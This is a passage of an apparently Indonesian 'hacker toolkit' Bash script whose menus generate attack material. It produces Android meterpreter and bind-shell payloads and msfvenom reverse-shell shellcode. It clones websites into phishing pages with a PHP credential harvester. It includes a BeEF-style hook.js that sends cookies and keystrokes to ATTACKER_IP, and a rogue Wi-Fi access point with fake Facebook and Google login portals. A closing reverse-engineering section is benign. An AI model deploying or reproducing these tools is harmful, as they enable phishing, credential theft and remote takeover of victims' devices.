                    warning "Install: apt install aapt dx default-jdk"
                fi
                echo ""
                echo -e "${YELLOW}Sign APK untuk bypass Google Play Protect:${NC}"
                echo "  jarsigner -keystore mykey.keystore $out_dir/$apk_name alias"
                echo ""
                echo -e "${YELLOW}Handler:${NC}"
                echo "  msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD android/meterpreter/reverse_tcp; set LHOST $android_host; set LPORT $android_port; exploit'"
            else
                warning "msfvenom tidak tersedia. Install: apt install metasploit-framework"
            fi
            ;;
        2)
            cat > "$out_dir/android_bind.py" << APYEOF
#!/usr/bin/env python3
print("[*] Android bind shell generator")
code = '''
import socket, subprocess, os
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(('0.0.0.0', $android_port))
s.listen(1)
print("[*] Listening on port $android_port...")
conn, addr = s.accept()
print("[+] Connection from", addr)
os.dup2(conn.fileno(), 0)
os.dup2(conn.fileno(), 1)
os.dup2(conn.fileno(), 2)
subprocess.call(["/system/bin/sh", "-i"])
'''
open("bind_shell.py", "w").write(code)
print("[*] Created: bind_shell.py (port $android_port)")
APYEOF
            chmod +x "$out_dir/android_bind.py"
            success "Android bind shell generator: $out_dir/android_bind.py"
            echo -e "${YELLOW}Jalankan di Termux Android: python3 android_bind.py${NC}"
            echo "  lalu connect dengan: nc -v IP_ANDROID $android_port"
            ;;
    esac
    pause
}

run_shellcode_generator() {
    banner
    header "SHELLCODE GENERATOR — Generate Shellcode with msfvenom"
    echo ""
    echo -ne "${GREEN}[→]${NC} LHOST: "
    read -r sc_host
    echo -ne "${GREEN}[→]${NC} LPORT: "
    read -r sc_port
    [[ -z "$sc_host" ]] && { warning "Batal"; pause; return; }
    [[ -z "$sc_port" ]] && sc_port="4444"

    local out_dir="$BH_DIR/output/payloads/shellcode_$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$out_dir"

    echo ""
    echo -e "${YELLOW}Pilih format shellcode:${NC}"
    echo "  1) Linux x86 — msfvenom shell_reverse_tcp (c format)"
    echo "  2) Linux x64 — msfvenom shell_reverse_tcp (c format)"
    echo "  3) Windows x86 — msfvenom shell_reverse_tcp (c format)"
    echo "  4) Windows x64 — msfvenom shell_reverse_tcp (c format)"
    echo "  5) Linux bind shell shellcode (c format)"
    echo "  6) Generate all formats"
    echo "  7) Manual NASM shellcode (exec /bin/sh)"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r sc_choice

    case $sc_choice in
        1) local fmt="linux/x86/shell_reverse_tcp"; local arch="x86"; local plat="linux" ;;
        2) local fmt="linux/x64/shell_reverse_tcp"; local arch="x64"; local plat="linux" ;;
        3) local fmt="windows/shell_reverse_tcp"; local arch="x86"; local plat="windows" ;;
        4) local fmt="windows/x64/shell_reverse_tcp"; local arch="x64"; local plat="windows" ;;
        5)
            echo -ne "${GREEN}[→]${NC} Bind port: "
            read -r bind_sc_port
            [[ -z "$bind_sc_port" ]] && bind_sc_port="4444"
            echo ""
            if command -v msfvenom &>/dev/null; then
                info "Generating Linux x86 bind shell shellcode..."
                msfvenom -p linux/x86/shell_bind_tcp LPORT="$bind_sc_port" -f c -o "$out_dir/bind_shellcode.c" 2>/dev/null
                success "Shellcode: $out_dir/bind_shellcode.c"
                echo -e "${YELLOW}Compile: gcc -fno-stack-protector -z execstack shellcode.c -o shellcode${NC}"
            else
                warning "msfvenom tidak tersedia"
            fi
            pause
            return
            ;;
        6)
            for f in "linux/x86/shell_reverse_tcp" "linux/x64/shell_reverse_tcp" "windows/shell_reverse_tcp" "windows/x64/shell_reverse_tcp"; do
                local fname=$(echo "$f" | tr '/' '_')
                info "Generating $f..."
                msfvenom -p "$f" LHOST="$sc_host" LPORT="$sc_port" -f c -o "$out_dir/${fname}.c" 2>/dev/null
            done
            success "All shellcode formats in $out_dir/"
            pause
            return
            ;;
        7)
            echo ""
            cat > "$out_dir/shellcode.asm" << 'ASMEOF'
BITS 32
global _start
_start:
    xor eax, eax
    push eax
    push 0x68732f2f
    push 0x6e69622f
    mov ebx, esp
    push eax
    push ebx
    mov ecx, esp
    xor edx, edx
    mov al, 11
    int 0x80
ASMEOF
            success "NASM shellcode: $out_dir/shellcode.asm"
            echo ""
            echo -e "${YELLOW}Compile & test:${NC}"
            echo "  nasm -f elf32 $out_dir/shellcode.asm -o /tmp/shellcode.o"
            echo "  ld -m elf_i386 /tmp/shellcode.o -o /tmp/shellcode"
            echo "  /tmp/shellcode"
            pause
            return
            ;;
        *)
            warning "Pilihan gak ada!"
            pause
            return
            ;;
    esac

    if command -v msfvenom &>/dev/null; then
        info "Generating $plat $arch shellcode..."
        msfvenom -p "$fmt" LHOST="$sc_host" LPORT="$sc_port" -f c -o "$out_dir/shellcode.c" 2>/dev/null
        success "Shellcode generated: $out_dir/shellcode.c"
        echo ""
        echo -e "${YELLOW}=== SHELLCODE ($fmt) ===${NC}"
        cat "$out_dir/shellcode.c"
        echo ""
        echo ""
        echo -e "${YELLOW}Length:$(wc -c < "$out_dir/shellcode.c") bytes${NC}"
    else
        warning "msfvenom tidak tersedia. Install: apt install metasploit-framework"
    fi
    pause
}

# ══════════════════════════════════════════════════════════════
# CAT 12: SOCIAL ENGINEERING
# ══════════════════════════════════════════════════════════════
show_hacker_cat12() {
    while true; do
        banner
        header " CAT 12 — SOCIAL ENGINEERING (5 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Phishing Page Gen  — Generate phishing page (clone URL)"
        echo -e "${RED}  2)${NC} SET Launcher       — Launch Social Engineering Toolkit"
        echo -e "${RED}  3)${NC} BeEF Launcher      — Launch BeEF browser exploitation"
        echo -e "${RED}  4)${NC} Evilginx2 Launcher — Launch evilginx2 phish proxy"
        echo -e "${RED}  5)${NC} Fake AP Captive Portal — Create fake AP + captive portal"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_phishing_page_gen ;;
            2) run_set_launcher ;;
            3) run_beef_launcher ;;
            4) run_evilginx_launcher ;;
            5) run_fake_ap_captive ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

run_phishing_page_gen() {
    banner
    header "PHISHING PAGE GENERATOR — Clone a Website for Phishing"
    echo ""
    echo -ne "${GREEN}[→]${NC} URL target phishing (contoh: https://login.example.com): "
    read -r phish_url
    [[ -z "$phish_url" ]] && { warning "Batal"; pause; return; }

    local out_dir="$BH_DIR/output/phishing/$(echo "$phish_url" | sed 's|https\?://||' | tr '/?:&' '_' | head -c 30)_$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$out_dir"

    info "Cloning $phish_url ..."

    if command -v httrack &>/dev/null; then
        httrack "$phish_url" -O "$out_dir/clone" --quiet 2>/dev/null
        if [[ -d "$out_dir/clone" ]]; then
            success "Website cloned dengan httrack!"
            mv "$out_dir/clone"/*/* "$out_dir/" 2>/dev/null
            rm -rf "$out_dir/clone"
        fi
    fi

    if [[ ! -f "$out_dir/index.html" ]]; then
        info "Downloading with curl..."
        curl -s -L -o "$out_dir/index.html" --user-agent "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36" "$phish_url" 2>/dev/null
    fi

    if [[ -f "$out_dir/index.html" ]]; then
        local harvest_php="$out_dir/harvest.php"
        cat > "$harvest_php" << 'PHPEOF'
<?php
$logfile = 'credentials.txt';
$data = "";
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    foreach ($_POST as $key => $value) {
        $data .= $key . ": " . $value . "\n";
    }
    $data .= "--- IP: " . $_SERVER['REMOTE_ADDR'] . " | " . date('Y-m-d H:i:s') . " ---\n\n";
    file_put_contents($logfile, $data, FILE_APPEND);
    header('Location: https://www.google.com');
    exit;
}
?>
PHPEOF

        sed -i 's|<form|<form action="harvest.php" method="POST"|g' "$out_dir/index.html" 2>/dev/null

        success "Phishing page created in: $out_dir"
        echo ""
        echo -e "${YELLOW}╔══════════════════════════════════════════════════╗${NC}"
        echo -e "${YELLOW}║${NC}  Serve dengan PHP:                               ${YELLOW}║${NC}"
        echo -e "${YELLOW}║${NC}  ${GREEN}cd $out_dir && php -S 0.0.0.0:8080${NC}               ${YELLOW}║${NC}"
        echo -e "${YELLOW}║${NC}  Target buka: http://IP_ATTACKER:8080              ${YELLOW}║${NC}"
        echo -e "${YELLOW}║${NC}  Credentials saved to: credentials.txt             ${YELLOW}║${NC}"
        echo -e "${YELLOW}╚══════════════════════════════════════════════════╝${NC}"
        echo ""
        touch "$out_dir/credentials.txt"
        info "Cek credential: tail -f $out_dir/credentials.txt"
    else
        error "Gagal cloning website"
    fi
    pause
}

run_set_launcher() {
    banner
    header "SET LAUNCHER — Social Engineering Toolkit"
    echo ""
    install_tool_wrapper "SET" "setoolkit" "set"

    if command -v setoolkit &>/dev/null; then
        echo ""
        echo -e "${YELLOW}Pilih mode SET:${NC}"
        echo "  1) Spear-Phishing Attack Vector"
        echo "  2) Website Attack Vectors"
        echo "  3) Infectious Media Generator"
        echo "  4) Create a Payload and Listener"
        echo "  5) Mass Mailer Attack"
        echo "  6) Arduino-Based Attack Vector"
        echo "  7) Wireless Access Point Attack Vector"
        echo "  8) QRCode Generator Attack Vector"
        echo "  9) Powershell Attack Vectors"
        echo "  S) SET Interactive Menu (full)"
        echo ""
        echo -ne "${GREEN}[→]${NC} Pilih: "
        read -r set_mode

        case $set_mode in
            [Ss])
                info "Launching SET interactive menu..."
                setoolkit
                ;;
            1|2|3|4|5|6|7|8|9)
                info "Launching SET dengan mode $set_mode..."
                echo -e "${YELLOW}SET akan jalan. Ikuti menu SET.${NC}"
                sleep 2
                setoolkit
                ;;
            *)
                warning "Pilihan gak ada, launching SET default..."
                setoolkit
                ;;
        esac
    else
        warning "SET tidak terinstall"
        echo -e "${YELLOW}Install: apt install set${NC}"
        echo ""
        if confirm "Install SET sekarang?"; then
            sudo apt-get install -y set 2>/dev/null
            if command -v setoolkit &>/dev/null; then
                success "SET installed! Launching..."
                setoolkit
            fi
        fi
    fi
    pause
}

run_beef_launcher() {
    banner
    header "BEEF LAUNCHER — Browser Exploitation Framework"
    echo ""
    install_tool_wrapper "BeEF" "beef-xss" "beef-xss"

    if command -v beef-xss &>/dev/null; then
        echo ""
        echo -e "${YELLOW}[!] BeEF akan jalan. Default credentials:${NC}"
        echo -e "     ${GREEN}Username: beef${NC}"
        echo -e "     ${GREEN}Password: beef${NC}"
        echo ""
        echo -e "${YELLOW}Panel URL: http://localhost:3000/ui/panel${NC}"
        echo -e "${YELLOW}Hook URL: http://IP_ATTACKER:3000/hook.js${NC}"
        echo ""
        if confirm "Launch BeEF sekarang?"; then
            info "Launching BeEF..."
            beef-xss
        fi
    else
        warning "BeEF tidak terinstall"
        echo -e "${YELLOW}Install: apt install beef-xss${NC}"
        echo ""
        if confirm "Install BeEF sekarang?"; then
            sudo apt-get install -y beef-xss 2>/dev/null
            if command -v beef-xss &>/dev/null; then
                success "BeEF installed! Launching..."
                beef-xss
            fi
        fi
        echo ""
        echo -e "${YELLOW}=== BeEF Manual Setup ===${NC}"
        local out_dir="$BH_DIR/output/beef_$(date +%Y%m%d_%H%M%S)"
        mkdir -p "$out_dir"
        cat > "$out_dir/hook.js" << 'BEEFJS'
(function() {
    var server = 'http://ATTACKER_IP:3000';
    setInterval(function() {
        var data = {
            url: window.location.href,
            cookies: document.cookie,
            userAgent: navigator.userAgent,
            platform: navigator.platform
        };
        var img = new Image();
        img.src = server + '/beacon?data=' + encodeURIComponent(JSON.stringify(data));
    }, 5000);
    document.addEventListener('keypress', function(e) {
        var img = new Image();
        img.src = server + '/keylog?k=' + e.key + '&url=' + encodeURIComponent(window.location.href);
    });
})();
BEEFJS
        echo -e "${YELLOW}Manual hook.js created: $out_dir/hook.js${NC}"
        echo -e "${YELLOW}Target buka: <script src='http://IP_ATTACKER:3000/hook.js'></script>${NC}"
    fi
    pause
}

run_evilginx_launcher() {
    banner
    header "EVILGINX2 LAUNCHER — Phishing Proxy Framework"
    echo ""
    install_tool_wrapper "evilginx2" "evilginx2" "evilginx2"

    if command -v evilginx2 &>/dev/null; then
        echo ""
        echo -e "${YELLOW}[!] evilginx2 — Man-in-the-Middle phishing proxy${NC}"
        echo ""
        echo -e "${YELLOW}Pilih aksi:${NC}"
        echo "  1) Launch evilginx2 interactive"
        echo "  2) Show available phishlets"
        echo "  3) Setup evilginx2 config"
        echo ""
        echo -ne "${GREEN}[→]${NC} Pilih: "
        read -r evil_choice

        case $evil_choice in
            1) evilginx2 ;;
            2) ls -la /usr/share/evilginx/phishlets/ 2>/dev/null || ls -la /usr/share/evilginx2/phishlets/ 2>/dev/null || echo "Cek /usr/share/evilginx*/phishlets/" ;;
            3) evilginx2 -p /usr/share/evilginx2/phishlets/ ;;
        esac
    else
        warning "evilginx2 tidak terinstall"
        echo -e "${YELLOW}Install:${NC}"
        echo "  git clone https://github.com/kgretzky/evilginx2.git /opt/evilginx2"
        echo "  cd /opt/evilginx2 && make"
        echo ""
        echo -e "${YELLOW}Atau install via apt: apt install evilginx2${NC}"
        echo ""
        info "Membuat evilginx2 config directory..."
        local ev_config="$BH_DIR/config/evilginx"
        mkdir -p "$ev_config"
        cat > "$ev_config/phishlet.yaml" << 'YAMLEOF'
name: 'Example Phishlet'
author: 'ARIF'
min_evilginx: 2.0.0
proxy_hosts:
  - {phish_sub: 'login', orig_sub: 'login', domain: 'example.com', session: true}
sub_filters:
  - {triggers_on: 'example.com', orig_sub: 'login', domain: 'example.com', search: 'action="https://', replace: 'action="https://login.', mimes: 'text/html'}
auth_tokens:
  - domain: 'example.com'
    keys: ['sessionid', 'token']
YAMLEOF
        success "Example phishlet config: $ev_config/phishlet.yaml"
    fi
    pause
}

run_fake_ap_captive() {
    banner
    header "FAKE AP CAPTIVE PORTAL — Rogue Access Point + Captive Portal"
    echo ""
    echo -e "${RED}[!] Butuh interface wireless & root${NC}"
    echo ""

    install_if_missing "hostapd"
    install_if_missing "dnsmasq"

    echo -ne "${GREEN}[→]${NC} Nama SSID (fake AP name): "
    read -r ap_ssid
    [[ -z "$ap_ssid" ]] && ap_ssid="Free WiFi"

    echo -ne "${GREEN}[→]${NC} Interface wireless (contoh: wlan0): "
    read -r ap_iface
    [[ -z "$ap_iface" ]] && ap_iface="wlan0"

    echo -ne "${GREEN}[→]${NC} Channel (1-11): "
    read -r ap_channel
    [[ -z "$ap_channel" ]] && ap_channel="6"

    local ap_dir="$BH_DIR/output/captive_$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$ap_dir"

    echo ""
    echo -e "${YELLOW}Pilih tipe captive portal:${NC}"
    echo "  1) Facebook Login"
    echo "  2) Google Login"
    echo "  3) Generic WiFi Login"
    echo "  4) Custom HTML"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r portal_choice

    local portal_html="$ap_dir/index.html"
    case $portal_choice in
        1)
            cat > "$portal_html" << 'HTMLEOF'
<!DOCTYPE html>
<html><head><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Facebook - Log In</title>
<style>body{font-family:Helvetica,Arial,sans-serif;background:#fff;margin:0;padding:20px}
h1{color:#1877f2;text-align:center} form{max-width:400px;margin:0 auto}
input{width:100%;padding:12px;margin:8px 0;border:1px solid #ddd;border-radius:6px;font-size:16px}
button{width:100%;padding:12px;background:#1877f2;color:#fff;border:none;border-radius:6px;font-size:18px;cursor:pointer}
</style></head><body>
<h1>Facebook</h1>
<form method="POST" action="captive.php">
<input type="text" name="email" placeholder="Email or Phone" required>
<input type="password" name="pass" placeholder="Password" required>
<button type="submit">Log In</button>
</form></body></html>
HTMLEOF
            ;;
        2)
            cat > "$portal_html" << 'HTMLEOF'
<!DOCTYPE html>
<html><head><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Google Sign-In</title>
<style>body{font-family:Roboto,Arial,sans-serif;background:#fff;margin:0;padding:20px;text-align:center}
.logo{font-size:48px;font-weight:bold;color:#4285f4;margin:30px 0}
input{width:90%;padding:14px;margin:10px 0;border:1px solid #ddd;border-radius:4px;font-size:16px}
button{width:90%;padding:14px;background:#4285f4;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer}
</style></head><body>
<div class="logo">G</div>
<h2>Sign in with Google</h2>
<form method="POST" action="captive.php">
<input type="email" name="email" placeholder="Email" required>
<input type="password" name="pass" placeholder="Password" required>
<button type="submit">Sign In</button>
</form></body></html>
HTMLEOF
            ;;
        3)
            cat > "$portal_html" << 'HTMLEOF'
<!DOCTYPE html>
<html><head><meta name="viewport" content="width=device-width,initial-scale=1">
<title>WiFi Login</title>
<style>body{font-family:Arial,sans-serif;background:linear-gradient(135deg,#667eea,#764ba2);color:#fff;margin:0;padding:20px;min-height:100vh}
h1{text-align:center;margin-top:50px;font-size:28px}
.card{background:#fff;border-radius:20px;padding:30px;max-width:400px;margin:30px auto;color:#333}
input{width:100%;padding:12px;margin:8px 0;border:2px solid #eee;border-radius:12px;font-size:16px;box-sizing:border-box}
button{width:100%;padding:14px;background:#667eea;color:#fff;border:none;border-radius:12px;font-size:18px;cursor:pointer}
.wifi-icon{text-align:center;font-size:64px;margin:20px 0}
</style></head><body>
<h1>Free WiFi Access</h1>
<div class="card">
<div class="wifi-icon">&#9773;</div>
<p style="color:#666;text-align:center">Please login to use the free WiFi service</p>
<form method="POST" action="captive.php">
<input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Connect</button>
</form></div></body></html>
HTMLEOF
            ;;
        4)
            echo -ne "${GREEN}[→]${NC} Path ke custom HTML file: "
            read -r custom_html
            if [[ -f "$custom_html" ]]; then
                cp "$custom_html" "$portal_html"
            else
                warning "File gak ditemukan, pake default"
                cat > "$portal_html" << 'HTMLEOF'
<!DOCTYPE html><html><body><h1>WiFi Login</h1>
<form method="POST" action="captive.php">
<input type="text" name="user" placeholder="Username"><br>
<input type="password" name="pass" placeholder="Password"><br>
<button type="submit">Login</button>
</form></body></html>
HTMLEOF
            fi
            ;;
    esac

    cat > "$ap_dir/captive.php" << 'PHPEOF'
<?php
$logfile = "creds.txt";
$data = "";
foreach ($_POST as $k => $v) {
    $data .= "$k: $v\n";
}
$data .= "IP: " . $_SERVER['REMOTE_ADDR'] . " | " . date('Y-m-d H:i:s') . "\n---\n";
file_put_contents($logfile, $data, FILE_APPEND);
header("Location: http://www.google.com");
exit;
PHPEOF

    cat > "$ap_dir/hostapd.conf" << HOSTAPDEOF
interface=$ap_iface
driver=nl80211
ssid=$ap_ssid
hw_mode=g
channel=$ap_channel
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
HOSTAPDEOF

    cat > "$ap_dir/dnsmasq.conf" << DNSMASQEOF
interface=$ap_iface
dhcp-range=192.168.1.2,192.168.1.100,255.255.255.0,24h
dhcp-option=3,192.168.1.1
dhcp-option=6,192.168.1.1
server=8.8.8.8
log-queries
log-dhcp
address=/#/192.168.1.1
DNSMASQEOF

    echo ""
    echo -e "${YELLOW}══════ FAKE AP CONFIGURATION ══════${NC}"
    echo -e "  SSID:     ${GREEN}$ap_ssid${NC}"
    echo -e "  Interface: ${GREEN}$ap_iface${NC}"
    echo -e "  Channel:  ${GREEN}$ap_channel${NC}"
    echo -e "  Gateway:  ${GREEN}192.168.1.1${NC}"
    echo ""
    echo -e "${YELLOW}Deploy commands (as root):${NC}"
    echo "  airmon-ng check kill"
    echo "  ip link set $ap_iface up"
    echo "  ip addr add 192.168.1.1/24 dev $ap_iface"
    echo "  hostapd $ap_dir/hostapd.conf &"
    echo "  dnsmasq -C $ap_dir/dnsmasq.conf -d &"
    echo "  php -S 192.168.1.1:80 -t $ap_dir"
    echo ""
    info "Cek credential: tail -f $ap_dir/creds.txt"
    pause
}

# ══════════════════════════════════════════════════════════════
# CAT 13: REVERSE ENGINEERING
# ══════════════════════════════════════════════════════════════
show_hacker_cat13() {
    while true; do
        banner
        header " CAT 13 — REVERSE ENGINEERING (5 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Binary Analysis    — Analyze binary files (file/checksec)"
        echo -e "${RED}  2)${NC} Hex Dump           — Hex dump & edit binary files"
        echo -e "${RED}  3)${NC} Strings Extraction — Extract readable strings from binary"
        echo -e "${RED}  4)${NC} Debugger Launcher  — Launch GDB, radare2, or edb"
        echo -e "${RED}  5)${NC} APKTool            — Decompile & analyze APK files"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_binary_analysis ;;
            2) run_hex_dump ;;
            3) run_strings_extraction ;;
            4) run_debugger_launcher ;;
            5) run_apktool ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

run_binary_analysis() {
    banner
    header "BINARY ANALYSIS — Analyze Binary Files"
    echo ""
    echo -ne "${GREEN}[→]${NC} Path to binary file: "
    read -r bin_file
    [[ -z "$bin_file" || ! -f "$bin_file" ]] && { warning "File gak ditemukan!"; pause; return; }

    install_if_missing "file"
    install_if_missing "binutils"

    echo ""
    echo -e "${YELLOW}══════ FILE INFO ══════${NC}"
    file "$bin_file"
    echo ""
    echo -e "${YELLOW}══════ FILE SIZE ══════${NC}"
    ls -lh "$bin_file" | awk '{print "Size:", $5}'
    echo ""
    echo -e "${YELLOW}══════ HEX SIGNATURE ══════${NC}"
    xxd -l 16 "$bin_file" | head -1
    echo ""

    if readelf -h "$bin_file" &>/dev/null; then
        echo -e "${YELLOW}══════ ELF HEADER ══════${NC}"
        readelf -h "$bin_file" 2>/dev/null
        echo ""
        echo -e "${YELLOW}══════ SECTIONS ══════${NC}"
        readelf -S "$bin_file" 2>/dev/null | head -20
        echo ""
        echo -e "${YELLOW}══════ SYMBOLS (first 30) ══════${NC}"
        nm "$bin_file" 2>/dev/null | head -30
        echo ""
        echo -e "${YELLOW}══════ SECURITY CHECKS ══════${NC}"
        echo "PIE:      $(readelf -h "$bin_file" 2>/dev/null | grep -q 'DYN' && echo 'Enabled' || echo 'Disabled')"
        echo "NX:       $(readelf -l "$bin_file" 2>/dev/null | grep -q 'GNU_STACK' && echo 'Enabled' || echo 'Disabled')"
        echo "RELRO:    $(readelf -l "$bin_file" 2>/dev/null | grep -q 'RELRO' && echo 'Full' || echo 'None')"
        echo "Canary:   $(readelf -s "$bin_file" 2>/dev/null | grep -q '__stack_chk_fail' && echo 'Enabled' || echo 'Disabled')"
    elif command -v peinfo &>/dev/null; then
        echo -e "${YELLOW}══════ PE HEADER ══════${NC}"
        peinfo "$bin_file" 2>/dev/null | head -20
    else
        objdump -f "$bin_file" 2>/dev/null | head -10
    fi

    echo ""
    echo -e "${YELLOW}══════ DYNAMIC IMPORTS ══════${NC}"
    objdump -T "$bin_file" 2>/dev/null | head -20

    echo ""
    info "Analysis complete!"
    pause
}

run_hex_dump() {
    banner
    header "HEX DUMP — Hex Dump & Edit Binary Files"
    echo ""
    echo -ne "${GREEN}[→]${NC} Path to file: "
    read -r hex_file
    [[ -z "$hex_file" || ! -f "$hex_file" ]] && { warning "File gak ditemukan!"; pause; return; }

    echo ""
    echo -e "${YELLOW}1) Full hex dump (xxd)${NC}"
    echo -e "${YELLOW}2) First 512 bytes (boot sector)${NC}"
    echo -e "${YELLOW}3) Hex dump with ASCII sidebar${NC}"
    echo -e "${YELLOW}4) Edit hex in file${NC}"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r hex_choice

    case $hex_choice in
        1)
            echo -e "${YELLOW}══════ HEX DUMP ══════${NC}"
            xxd "$hex_file" | head -100
            local total=$(wc -c < "$hex_file")
            local shown=$((100 * 16))
            [[ $total -gt $shown ]] && echo -e "${DIM}... ($((total - shown)) more bytes)${NC}"
            ;;
        2)
            echo -e "${YELLOW}══════ FIRST 512 BYTES ══════${NC}"
            xxd -l 512 "$hex_file"
            echo ""
            local sig=$(xxd -l 4 -p "$hex_file")
            echo -e "${YELLOW}Signature: 0x$sig${NC}"
            case $sig in
                "7f454c46") echo -e "${GREEN}[ELF]${NC} Linux/Unix executable" ;;
                "4d5a"*)     echo -e "${GREEN}[MZ]${NC} Windows PE executable" ;;
                "89504e47") echo -e "${GREEN}[PNG]${NC} PNG image" ;;
                ffd8ffe*)   echo -e "${GREEN}[JPEG]${NC} JPEG image" ;;
                "504b0304") echo -e "${GREEN}[ZIP]${NC} ZIP archive / APK / DOCX" ;;
                "25504446") echo -e "${GREEN}[PDF]${NC} PDF document" ;;
                *) echo -e "${YELLOW}[Unknown]${NC}" ;;
            esac
            ;;
        3)
            echo -e "${YELLOW}══════ HEX + ASCII ══════${NC}"
            xxd "$hex_file" | head -50
            ;;
        4)
            echo -ne "${GREEN}[→]${NC} Offset (hex, contoh: 1F4): "
            read -r hex_offset
            echo -ne "${GREEN}[→]${NC} Current bytes (hex, contoh: 9090): "
            read -r hex_old
            echo -ne "${GREEN}[→]${NC} New bytes (hex, contoh: cccc): "
            read -r hex_new
            if [[ -n "$hex_offset" && -n "$hex_old" && -n "$hex_new" ]]; then
                info "Membuat backup: ${hex_file}.bak"
                cp "$hex_file" "${hex_file}.bak"
                printf "$hex_new" | xxd -r -p | dd of="$hex_file" bs=1 seek=$((16#$hex_offset)) conv=notrunc 2>/dev/null
                success "Patched at offset 0x$hex_offset"
            fi
            ;;
    esac
    pause
}

run_strings_extraction() {
    banner
    header "STRINGS EXTRACTION — Extract Readable Strings from Binary"
    echo ""
    echo -ne "${GREEN}[→]${NC} Path to binary/file: "
    read -r str_file
    [[ -z "$str_file" || ! -f "$str_file" ]] && { warning "File gak ditemukan!"; pause; return; }

    install_if_missing "binutils"

    echo ""
    echo -e "${YELLOW}1) Extract all strings (min 4 chars)${NC}"
    echo -e "${YELLOW}2) Extract strings with offsets${NC}"
    echo -e "${YELLOW}3) Search for specific keyword in strings${NC}"
    echo -e "${YELLOW}4) Extract URLs/IPs from binary${NC}"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r str_choice

    case $str_choice in
        1)
            echo -e "${YELLOW}══════ EXTRACTED STRINGS ══════${NC}"
            strings "$str_file" | head -200
            local total=$(strings "$str_file" | wc -l)
            echo ""
            echo -e "${DIM}Total: $total strings${NC}"
            local outfile="$BH_DIR/output/strings_$(basename "$str_file")_$(date +%Y%m%d_%H%M%S).txt"
            mkdir -p "$BH_DIR/output"
            strings "$str_file" > "$outfile" 2>/dev/null
            success "All strings saved: $outfile"
            ;;
        2)
            echo -e "${YELLOW}══════ STRINGS WITH OFFSETS ══════${NC}"
            strings -t x "$str_file" | head -100
            local outfile="$BH_DIR/output/strings_hex_$(basename "$str_file")_$(date +%Y%m%d_%H%M%S).txt"
            mkdir -p "$BH_DIR/output"
            strings -t x "$str_file" > "$outfile" 2>/dev/null
            success "Saved: $outfile"
            ;;
        3)
            echo -ne "${GREEN}[→]${NC} Keyword to search: "
            read -r keyword
            [[ -z "$keyword" ]] && { warning "Batal"; pause; return; }
            echo ""
            echo -e "${YELLOW}══════ STRINGS MATCHING '$keyword' ══════${NC}"
            strings "$str_file" | grep -i "$keyword" | head -50
            local count=$(strings "$str_file" | grep -ic "$keyword")
            echo ""
            echo -e "${DIM}Found: $count matches${NC}"
            ;;
        4)
            echo -e "${YELLOW}══════ URLs ══════${NC}"
            strings "$str_file" | grep -oiE 'https?://[^"<> ]+' | sort -u | head -30
            echo ""
            echo -e "${YELLOW}══════ IP Addresses ══════${NC}"
            strings "$str_file" | grep -oiE '[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}' | sort -u | head -30
            echo ""
            echo -e "${YELLOW}══════ Email Addresses ══════${NC}"
            strings "$str_file" | grep -oiE '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' | sort -u | head -20
            ;;
    esac
    pause
}

run_debugger_launcher() {
    banner
    header "DEBUGGER LAUNCHER — GDB, Radare2, or EDB"
    echo ""
    echo -e "${YELLOW}Pilih debugger:${NC}"
    echo "  1) GDB (GNU Debugger) — classic"
    echo "  2) GDB with PEDA/Pwndbg (enhanced)"
    echo "  3) Radare2 — advanced RE framework"
    echo "  4) edb-debugger (Windows apps on Linux)"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r dbg_choice
    echo -ne "${GREEN}[→]${NC} Binary to debug (path, kosong skip): "
    read -r dbg_binary

    case $dbg_choice in
        1)
            install_if_missing "gdb"
            if [[ -f "$dbg_binary" ]]; then
                info "Launching GDB..."
                gdb -q "$dbg_binary"
            elif command -v gdb &>/dev/null; then
                warning "No binary specified, launching GDB tanpa target"
                gdb -q
            else
                warning "GDB tidak tersedia. Install: apt install gdb"
            fi
            ;;
        2)
            install_if_missing "gdb"
            if [[ ! -f "$HOME/.gdbinit-peda" && ! -f "$HOME/.gdbinit-gef" ]]; then
                info "Mendownload PEDA..."
                git clone https://github.com/longld/peda.git /tmp/peda 2>/dev/null
                echo "source /tmp/peda/peda.py" > "$HOME/.gdbinit" 2>/dev/null
                success "PEDA installed!"
            fi
            if [[ -f "$dbg_binary" ]]; then
                gdb -q "$dbg_binary"
            else
                gdb -q
            fi
            ;;
        3)
            install_if_missing "radare2"
            if [[ -f "$dbg_binary" ]]; then
                info "Launching radare2..."
                r2 "$dbg_binary"
            elif command -v r2 &>/dev/null; then
                r2
            else
                warning "radare2 tidak tersedia. Install: apt install radare2"
            fi
            ;;
        4)
            install_if_missing "edb-debugger"
            if command -v edb &>/dev/null; then
